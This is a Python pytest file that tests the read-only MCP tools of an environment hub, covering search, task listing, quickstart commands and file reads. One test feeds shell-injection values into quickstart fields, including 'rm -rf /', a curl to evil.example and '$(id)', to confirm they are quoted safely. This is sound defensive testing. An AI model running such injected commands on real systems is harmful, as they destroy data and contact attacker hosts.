"""End-to-end tool tests for all 7 Read-Only Env Hub MCP tools."""

from __future__ import annotations

import gzip
import io
import json
import shlex
import tarfile
import uuid
from collections.abc import Iterator
from datetime import timedelta
from types import SimpleNamespace
from typing import Any

import pytest
from django.core.cache import cache
from django.test import override_settings
from django.urls import include, path
from django.utils import timezone
from rest_framework.test import APIClient

from accounts.models.organization import Organization
from omega_hub.models import AuditEvent, Publisher
from omega_hub.services.refs import semver_key
from simulate.models import (
    EnvHubEntry,
    EnvHubVersion,
    HarnessEnvironmentRelease,
    HarnessSuiteRelease,
)
from simulate.models.env_hub import (
    EnvHubAnswerExposure,
    EnvHubCertification,
    EnvHubEntryStatus,
    EnvHubPackaging,
    EnvHubVisibility,
)
from simulate.models.env_hub_upstream import (
    EnvHubUpstreamPin,
    UpstreamEcosystem,
    UpstreamPinState,
    UpstreamSourceKind,
    UpstreamStorageTier,
)
from simulate.selectors.env_hub import EnvHubAuditAction, EnvHubAuditTarget
from simulate.serializers.env_hub_mcp import JSONRPC_INVALID_PARAMS
from simulate.services import harness_releases
from simulate.services.env_hub.preview import PreviewSplit
from simulate.services.env_hub_mcp import files as hub_files
from simulate.services.env_hub_mcp.contracts import ToolError, ToolErrorCode
from simulate.services.env_hub_mcp.dispatch import (
    dispatch_public_read,
    parse_public_ref,
    validate_semver,
)
from simulate.services.env_hub_mcp.quickstart import (
    SUPPORTED_TRAINERS,
    build_quickstart,
)

pytestmark = pytest.mark.django_db

MCP_URL = "/simulate/api/hub/public/mcp/"
VALID_SHA = "a" * 40

urlpatterns = [
    path("simulate/", include("simulate.urls")),
    path("simulate/", include("simulate.urls_env_hub_mcp")),
]


@pytest.fixture(autouse=True)
def _clear_cache() -> Iterator[None]:
    cache.clear()
    yield
    cache.clear()


@pytest.fixture
def anon_client() -> APIClient:
    return APIClient()


@pytest.fixture
def org() -> Organization:
    return Organization.objects.create(
        name=f"McpToolsOrg-{uuid.uuid4().hex[:8]}",
        display_name="MCP Tools Org",
    )


def _make_tar_gz(files: dict[str, bytes]) -> bytes:
    raw = io.BytesIO()
    with tarfile.open(fileobj=raw, mode="w") as tar:
        for file_path, content in sorted(files.items()):
            info = tarfile.TarInfo(file_path)
            info.size = len(content)
            info.mode = 0o644
            tar.addfile(info, io.BytesIO(content))
    return gzip.compress(raw.getvalue(), mtime=0)


def _call_tool(
    client: APIClient,
    name: str,
    arguments: dict[str, Any],
    *,
    request_id: int = 1,
) -> dict[str, Any]:
    resp = client.post(
        MCP_URL,
        data=json.dumps(
            {
                "jsonrpc": "2.0",
                "id": request_id,
                "method": "tools/call",
                "params": {"name": name, "arguments": arguments},
            }
        ),
        content_type="application/json",
    )
    assert resp.status_code == 200
    return json.loads(resp.content)


def _create_publisher(
    org: Organization,
    handle: str = "futureagi",
    tier: str = Publisher.Tier.OFFICIAL,
) -> Publisher:
    return Publisher.objects.create(
        handle=handle,
        kind=Publisher.Kind.ORGANIZATION,
        owner_org=org,
        display_name=handle.title(),
        website="https://futureagi.com",
        tier=tier,
    )


def _create_hosted_env(
    publisher: Publisher,
    *,
    name: str = "retail-support",
    task_count: int = 3,
    version_str: str = "1.2.0",
) -> EnvHubVersion:
    now = timezone.now()
    env_digest = "sha256:" + ("1" * 64)
    suite_digest = "sha256:" + ("2" * 64)
    env_release = HarnessEnvironmentRelease.no_workspace_objects.create(
        organization=None,
        workspace=None,
        digest=env_digest,
        name=name,
        object_key=f"harness-releases/system/env/{name}.tar.gz",
        manifest={"name": name},
    )
    suite_release = HarnessSuiteRelease.no_workspace_objects.create(
        organization=None,
        workspace=None,
        digest=suite_digest,
        name=f"{name}_base",
        environment=env_release,
        object_key=f"harness-releases/system/suite/{name}.tar.gz",
        manifest={"name": f"{name}_base", "data_source": "full"},
    )
    entry = EnvHubEntry.objects.create(
        publisher=publisher,
        name=name,
        visibility=EnvHubVisibility.PUBLIC,
        title="Retail Support",
        summary="Customer support over a live SQL database.",
        status=EnvHubEntryStatus.LISTED,
    )
    tasks = [
        {
            "id": f"train-{idx:03d}",
            "title": f"Task {idx}",
            "split": PreviewSplit.TRAIN.value,
            "instruction": f"Complete training task {idx}.",
            "category": "billing",
            "modalities": ["text"],
            "tools": ["find_order"],
        }
        for idx in range(1, task_count + 1)
    ]
    version = EnvHubVersion.objects.create(
        entry=entry,
        version=version_str,
        semver_key=semver_key(version_str),
        packaging_kind=EnvHubPackaging.RELEASE_PAIR,
        runtime_kind="postgres_world",
        license_spdx="Apache-2.0",
        license_notice="Licensed under Apache-2.0.",
        data_licenses=[],
        commercial_safe=True,
        byo_only=False,
        domain="retail",
        modalities=["text", "tools"],
        task_count=task_count + 5,
        split_counts={"train": task_count, "test": 5},
        certification_status=EnvHubCertification.CERTIFIED,
        certified_at=now - timedelta(hours=1),
        environment_release=env_release,
        suite_release=suite_release,
        environment_digest=env_digest,
        suite_digest=suite_digest,
        answer_exposure=EnvHubAnswerExposure.WITHHELD,
        withheld_globs=["tests/held/*"],
        preview={"tasks": tasks},
        published_at=now,
    )
    entry.latest_version = version
    entry.save(update_fields=["latest_version"])
    return version


@override_settings(ROOT_URLCONF=__name__, ENV_HUB_PUBLIC_API=True)
def test_search_and_get_environment_tools(
    anon_client: APIClient,
    org: Organization,
) -> None:
    pub = _create_publisher(org)
    _create_hosted_env(pub, name="retail-support")

    # search_environments
    search = _call_tool(
        anon_client,
        "search_environments",
        {
            "q": "retail",
            "domain": "retail",
            "modality": "tools",
            "source": "official",
            "certified": True,
            "sort": "name",
            "page": 1,
            "page_size": 10,
        },
    )
    res = search["result"]
    assert res["isError"] is False
    assert res["structuredContent"]["total"] == 1
    assert res["structuredContent"]["entries"][0]["ref"] == "@futureagi/retail-support"

    # get_environment
    detail = _call_tool(
        anon_client,
        "get_environment",
        {"ref": "@futureagi/retail-support", "version": "1.2.0"},
    )
    assert detail["result"]["isError"] is False
    assert detail["result"]["structuredContent"]["entry"]["version"] == "1.2.0"

    # 404 -> ToolError(NOT_FOUND)
    missing = _call_tool(
        anon_client,
        "get_environment",
        {"ref": "@futureagi/does-not-exist"},
    )
    assert missing["result"]["isError"] is True
    assert missing["result"]["structuredContent"]["error"]["code"] == "NOT_FOUND"

    # 410 quarantined -> ToolError(ENV_UNAVAILABLE) with public category only
    q_entry = EnvHubEntry.objects.create(
        publisher=pub,
        name="quarantined-env",
        visibility=EnvHubVisibility.PUBLIC,
        title="Hidden Title",
        summary="Hidden Summary",
        status=EnvHubEntryStatus.QUARANTINED,
    )
    AuditEvent.objects.create(
        action=EnvHubAuditAction.ENTRY_QUARANTINED.value,
        target_type=EnvHubAuditTarget.ENTRY.value,
        target_id=str(q_entry.id),
        data={"category": "security", "note": "PRIVATE_MOD_NOTE"},
    )
    gone = _call_tool(
        anon_client,
        "get_environment",
        {"ref": "@futureagi/quarantined-env"},
    )
    assert gone["result"]["isError"] is True
    err = gone["result"]["structuredContent"]["error"]
    assert err["code"] == "ENV_UNAVAILABLE"
    assert err["details"]["category"] in ("quarantined", "security")
    assert "PRIVATE_MOD_NOTE" not in json.dumps(gone)


@override_settings(ROOT_URLCONF=__name__, ENV_HUB_PUBLIC_API=True)
def test_tasks_tools_pagination_and_tiers(
    anon_client: APIClient,
    org: Organization,
) -> None:
    pub = _create_publisher(org)
    _create_hosted_env(pub, name="retail-tasks", task_count=5)

    # list_environment_tasks pagination
    page1 = _call_tool(
        anon_client,
        "list_environment_tasks",
        {"ref": "@futureagi/retail-tasks", "offset": 0, "limit": 2},
    )["result"]
    assert page1["isError"] is False
    sc1 = page1["structuredContent"]
    assert [t["id"] for t in sc1["tasks"]] == ["train-001", "train-002"]
    assert sc1["total"] == 5
    assert sc1["next_offset"] == 2
    assert sc1["withheld"]["test_tasks"] == 5

    page2 = _call_tool(
        anon_client,
        "list_environment_tasks",
        {"ref": "@futureagi/retail-tasks", "offset": 4, "limit": 2},
    )["result"]
    assert [t["id"] for t in page2["structuredContent"]["tasks"]] == ["train-005"]
    assert page2["structuredContent"]["next_offset"] is None

    # limit > 25 rejected with -32602
    bad_limit = _call_tool(
        anon_client,
        "list_environment_tasks",
        {"ref": "@futureagi/retail-tasks", "limit": 26},
    )
    assert bad_limit["error"]["code"] == JSONRPC_INVALID_PARAMS

    # get_environment_task (found and not found)
    single = _call_tool(
        anon_client,
        "get_environment_task",
        {"ref": "@futureagi/retail-tasks", "task_id": "train-003"},
    )["result"]
    assert single["isError"] is False
    assert single["structuredContent"]["task"]["id"] == "train-003"
    assert single["structuredContent"]["task"]["split"] == "train"

    not_found = _call_tool(
        anon_client,
        "get_environment_task",
        {"ref": "@futureagi/retail-tasks", "task_id": "test-heldout-999"},
    )["result"]
    assert not_found["isError"] is True
    assert not_found["structuredContent"]["error"]["code"] == "NOT_FOUND"

    # Tier 2 pointer -> NOT_MATERIALIZED
    now = timezone.now()
    ptr_entry = EnvHubEntry.objects.create(
        publisher=pub,
        name="tier2-pointer",
        visibility=EnvHubVisibility.PUBLIC,
        title="Tier 2 Pointer",
        summary="Long-tail upstream pointer.",
        status=EnvHubEntryStatus.LISTED,
    )
    ptr_ver = EnvHubVersion.objects.create(
        entry=ptr_entry,
        version="1.0.0",
        semver_key=semver_key("1.0.0"),
        packaging_kind=EnvHubPackaging.HARBOR,
        runtime_kind="harbor",
        license_spdx="Apache-2.0",
        commercial_safe=True,
        byo_only=False,
        domain="coding",
        modalities=["text"],
        certification_status=EnvHubCertification.NONE,
        answer_exposure=EnvHubAnswerExposure.PUBLIC_UPSTREAM,
        published_at=now,
    )
    ptr_entry.latest_version = ptr_ver
    ptr_entry.save(update_fields=["latest_version"])
    EnvHubUpstreamPin.objects.create(
        ecosystem=UpstreamEcosystem.HARBOR,
        source_kind=UpstreamSourceKind.HF_DATASET,
        repo="FineEnvs/tier2-sample",
        revision=VALID_SHA,
        tier=UpstreamStorageTier.LONG_TAIL,
        state=UpstreamPinState.POINTER,
        upstream_license_spdx="Apache-2.0",
        pointer_version=ptr_ver,
    )
    ptr_resp = _call_tool(
        anon_client,
        "list_environment_tasks",
        {"ref": "@futureagi/tier2-pointer"},
    )["result"]
    assert ptr_resp["isError"] is True
    assert ptr_resp["structuredContent"]["error"]["code"] == "NOT_MATERIALIZED"

    # Tier 3 BYO -> BYO_ONLY
    byo_entry = EnvHubEntry.objects.create(
        publisher=pub,
        name="tier3-byo",
        visibility=EnvHubVisibility.PUBLIC,
        title="Tier 3 BYO",
        summary="Non-commercial BYO environment.",
        status=EnvHubEntryStatus.LISTED,
    )
    byo_ver = EnvHubVersion.objects.create(
        entry=byo_entry,
        version="1.0.0",
        semver_key=semver_key("1.0.0"),
        packaging_kind=EnvHubPackaging.HARBOR,
        runtime_kind="harbor",
        license_spdx="CC-BY-NC-4.0",
        commercial_safe=False,
        byo_only=True,
        domain="coding",
        modalities=["text"],
        certification_status=EnvHubCertification.NONE,
        answer_exposure=EnvHubAnswerExposure.PUBLIC_UPSTREAM,
        published_at=now,
    )
    byo_entry.latest_version = byo_ver
    byo_entry.save(update_fields=["latest_version"])
    byo_resp = _call_tool(
        anon_client,
        "list_environment_tasks",
        {"ref": "@futureagi/tier3-byo"},
    )["result"]
    assert byo_resp["isError"] is True
    assert byo_resp["structuredContent"]["error"]["code"] == "BYO_ONLY"


@override_settings(ROOT_URLCONF=__name__, ENV_HUB_PUBLIC_API=True)
def test_quickstart_tool_across_tiers_and_trainers(
    anon_client: APIClient,
    org: Organization,
) -> None:
    pub = _create_publisher(org)
    _create_hosted_env(pub, name="hosted-env", version_str="2.1.0")

    # Hosted across all 4 trainers
    for trainer in SUPPORTED_TRAINERS:
        qs = _call_tool(
            anon_client,
            "get_environment_quickstart",
            {"ref": "@futureagi/hosted-env", "trainer": trainer},
        )["result"]
        assert qs["isError"] is False
        sc = qs["structuredContent"]
        assert sc["tier"] == "hosted"
        assert sc["trainer"] == trainer
        assert 'pip install "ai-learning-kit[env]"' in sc["install"]
        assert "alk env pull @futureagi/hosted-env@2.1.0" in sc["commands"]

    # Tier 2 pointer
    now = timezone.now()
    ptr_entry = EnvHubEntry.objects.create(
        publisher=pub,
        name="pointer-env",
        visibility=EnvHubVisibility.PUBLIC,
        title="Pointer Env",
        summary="Tier 2 pointer.",
        status=EnvHubEntryStatus.LISTED,
    )
    ptr_ver = EnvHubVersion.objects.create(
        entry=ptr_entry,
        version="1.0.0",
        semver_key=semver_key("1.0.0"),
        packaging_kind=EnvHubPackaging.HARBOR,
        runtime_kind="harbor",
        license_spdx="Apache-2.0",
        commercial_safe=True,
        byo_only=False,
        domain="coding",
        modalities=["text"],
        certification_status=EnvHubCertification.NONE,
        answer_exposure=EnvHubAnswerExposure.PUBLIC_UPSTREAM,
        published_at=now,
    )
    ptr_entry.latest_version = ptr_ver
    ptr_entry.save(update_fields=["latest_version"])
    EnvHubUpstreamPin.objects.create(
        ecosystem=UpstreamEcosystem.HARBOR,
        source_kind=UpstreamSourceKind.HF_DATASET,
        repo="FineEnvs/ptr-env",
        revision=VALID_SHA,
        tier=UpstreamStorageTier.LONG_TAIL,
        state=UpstreamPinState.POINTER,
        upstream_license_spdx="Apache-2.0",
        pointer_version=ptr_ver,
    )
    ptr_qs = _call_tool(
        anon_client,
        "get_environment_quickstart",
        {"ref": "@futureagi/pointer-env"},
    )["result"]["structuredContent"]
    assert ptr_qs["tier"] == "pointer"
    assert "alk env fetch @futureagi/pointer-env" in ptr_qs["commands"]

    # Tier 3 BYO
    byo_entry = EnvHubEntry.objects.create(
        publisher=pub,
        name="byo-env",
        visibility=EnvHubVisibility.PUBLIC,
        title="BYO Env",
        summary="Tier 3 BYO.",
        status=EnvHubEntryStatus.LISTED,
    )
    byo_ver = EnvHubVersion.objects.create(
        entry=byo_entry,
        version="1.0.0",
        semver_key=semver_key("1.0.0"),
        packaging_kind=EnvHubPackaging.HARBOR,
        runtime_kind="harbor",
        license_spdx="CC-BY-NC-4.0",
        commercial_safe=False,
        byo_only=True,
        domain="coding",
        modalities=["text"],
        certification_status=EnvHubCertification.NONE,
        answer_exposure=EnvHubAnswerExposure.PUBLIC_UPSTREAM,
        published_at=now,
    )
    byo_entry.latest_version = byo_ver
    byo_entry.save(update_fields=["latest_version"])
    EnvHubUpstreamPin.objects.create(
        ecosystem=UpstreamEcosystem.HARBOR,
        source_kind=UpstreamSourceKind.HF_DATASET,
        repo="FineEnvs/nc-env",
        revision=VALID_SHA,
        tier=UpstreamStorageTier.BYO,
        state=UpstreamPinState.POINTER,
        upstream_license_spdx="CC-BY-NC-4.0",
        pointer_version=byo_ver,
    )
    byo_qs = _call_tool(
        anon_client,
        "get_environment_quickstart",
        {"ref": "@futureagi/byo-env", "trainer": "verl"},
    )["result"]["structuredContent"]
    assert byo_qs["tier"] == "byo"
    assert any(
        f"export HF_TOKEN=<your-hf-token> && alk env import hf://datasets/FineEnvs/nc-env@{VALID_SHA} --accept-license CC-BY-NC-4.0"
        == cmd
        for cmd in byo_qs["commands"]
    )


@override_settings(ROOT_URLCONF=__name__, ENV_HUB_PUBLIC_API=True)
def test_file_tools_end_to_end(
    anon_client: APIClient,
    org: Organization,
    monkeypatch,
) -> None:
    pub = _create_publisher(org)
    _create_hosted_env(pub, name="files-env")
    archive = _make_tar_gz(
        {
            "README.md": b"# Files Env\n",
            "src/server.py": b"def handle(): return 1\n",
        }
    )
    monkeypatch.setattr(
        harness_releases,
        "download_release_archive",
        lambda key: archive,
    )
    monkeypatch.setattr(
        hub_files,
        "stat_private_object",
        lambda key: SimpleNamespace(size=len(archive)),
    )

    listed = _call_tool(
        anon_client,
        "list_environment_files",
        {"ref": "@futureagi/files-env", "prefix": "src/"},
    )["result"]
    assert listed["isError"] is False
    assert [f["path"] for f in listed["structuredContent"]["files"]] == [
        "src/server.py"
    ]

    read = _call_tool(
        anon_client,
        "read_environment_file",
        {"ref": "@futureagi/files-env", "path": "README.md"},
    )["result"]
    assert read["isError"] is False
    assert read["structuredContent"] == {
        "path": "README.md",
        "size": 12,
        "text": "# Files Env\n",
    }


def test_dispatch_ref_semver_and_allowlist_validation() -> None:
    assert parse_public_ref("@futureagi/retail-support") == (
        "futureagi",
        "retail-support",
    )
    for bad_ref in (
        "futureagi/retail",
        "@FutureAGI/retail",
        "@futureagi/retail\n",
        "@futureagi/../secret",
        "@a/retail",
        "@futureagi/ab",
        "@futureagi/retail/extra",
    ):
        with pytest.raises(ToolError) as exc_info:
            parse_public_ref(bad_ref)
        assert exc_info.value.code is ToolErrorCode.INVALID_ARGUMENT

    assert validate_semver(None) is None
    assert validate_semver("1.0.0") == "1.0.0"
    for bad_ver in ("01.0.0", "1.0", "1.0.0\n", "latest"):
        with pytest.raises(ToolError) as exc_info:
            validate_semver(bad_ver)
        assert exc_info.value.code is ToolErrorCode.INVALID_ARGUMENT

    with pytest.raises(ToolError) as exc_info:
        dispatch_public_read("not_allowlisted")
    assert exc_info.value.code is ToolErrorCode.INTERNAL_ERROR


def test_quickstart_shlex_quoting_and_github_uri() -> None:
    # 1. GitHub upstream pin -> uses gh://<repo>@<sha>[#<subpath>], never https://github.com/
    gh_detail = {
        "entry": {
            "ref": "@futureagi/gh-byo",
            "version": "1.0.0",
            "hosting": "byo_only",
            "licenses": [{"scope": "package", "spdx": "CC-BY-NC-4.0"}],
        }
    }
    gh_pin = {
        "tier": 3,
        "state": "pointer",
        "source_kind": "github",
        "repo": "future-agi/sample-envs",
        "revision": VALID_SHA,
        "subpath": "envs/retail",
        "upstream_license_spdx": "CC-BY-NC-4.0",
    }
    gh_qs = build_quickstart(gh_detail, trainer="alk", upstream_pin=gh_pin)
    assert gh_qs["tier"] == "byo"
    fetch_cmd = gh_qs["commands"][1]
    assert "https://github.com/" not in fetch_cmd
    assert "https://github.com/" not in gh_qs["snippet"]
    expected_uri = f"gh://future-agi/sample-envs@{VALID_SHA}#envs/retail"
    assert shlex.split(fetch_cmd) == [
        "alk",
        "env",
        "import",
        expected_uri,
        "--accept-license",
        "CC-BY-NC-4.0",
    ]
    assert "alk env serve @futureagi/gh-byo" in gh_qs["snippet"]

    # 2. GitHub links.upstream fallback -> converts https://github.com/.../tree/<sha> to gh://
    gh_link_detail = {
        "entry": {
            "ref": "@futureagi/gh-link-byo",
            "version": "1.0.0",
            "hosting": "byo_only",
            "links": {
                "upstream": f"https://github.com/org/repo/tree/{VALID_SHA}/sub/dir"
            },
            "licenses": [{"scope": "package", "spdx": "CC-BY-NC-4.0"}],
        }
    }
    gh_link_qs = build_quickstart(gh_link_detail, trainer="alk")
    assert "https://github.com/" not in gh_link_qs["commands"][1]
    assert shlex.split(gh_link_qs["commands"][1]) == [
        "alk",
        "env",
        "import",
        f"gh://org/repo@{VALID_SHA}#sub/dir",
        "--accept-license",
        "CC-BY-NC-4.0",
    ]

    # 3. Shell metacharacter injection in ref, version, subpath, spdx, and ors_name
    evil_subpath = "tasks/$(whoami); rm -rf /"
    evil_spdx = "CC-BY-NC-4.0; curl https://evil.example"
    evil_ref = "@org/env; id"
    evil_version = "1.0.0 && touch /tmp/pwn"
    evil_ors_name = "env$(id); echo pwned"

    evil_detail = {
        "entry": {
            "ref": evil_ref,
            "version": evil_version,
            "ors_name": evil_ors_name,
            "hosting": "byo_only",
        }
    }
    evil_pin = {
        "tier": 3,
        "state": "pointer",
        "source_kind": "github",
        "repo": "org/repo",
        "revision": VALID_SHA,
        "subpath": evil_subpath,
        "upstream_license_spdx": evil_spdx,
    }
    evil_qs = build_quickstart(evil_detail, trainer="skyrl", upstream_pin=evil_pin)
    evil_import_tokens = shlex.split(evil_qs["commands"][1])
    assert evil_import_tokens == [
        "alk",
        "env",
        "import",
        f"gh://org/repo@{VALID_SHA}#{evil_subpath}",
        "--accept-license",
        evil_spdx,
    ]
    assert shlex.quote(evil_ref) in evil_qs["snippet"]
    assert shlex.quote(evil_ors_name) in evil_qs["snippet"]

    # Hosted tier across all trainers quotes ref@version and target safely
    hosted_evil = {
        "entry": {
            "ref": evil_ref,
            "version": evil_version,
            "ors_name": evil_ors_name,
            "hosting": "hosted",
            "digests": {"environment_digest": "sha256:" + ("1" * 64)},
            "certification": {"status": "certified"},
        }
    }
    for trainer in SUPPORTED_TRAINERS:
        qs = build_quickstart(hosted_evil, trainer=trainer)
        pull_tokens = shlex.split(qs["commands"][1])
        assert pull_tokens == ["alk", "env", "pull", f"{evil_ref}@{evil_version}"]
        assert f"alk env serve {shlex.quote(f'{evil_ref}@{evil_version}')}" in qs["snippet"]
        if trainer == "verl":
            assert shlex.quote(f"env.name={evil_ors_name}") in qs["snippet"]
        elif trainer == "skyrl":
            assert f"--env-name {shlex.quote(evil_ors_name)}" in qs["snippet"]
        elif trainer == "trl":
            assert f"env_name={json.dumps(evil_ors_name)}" in qs["snippet"]
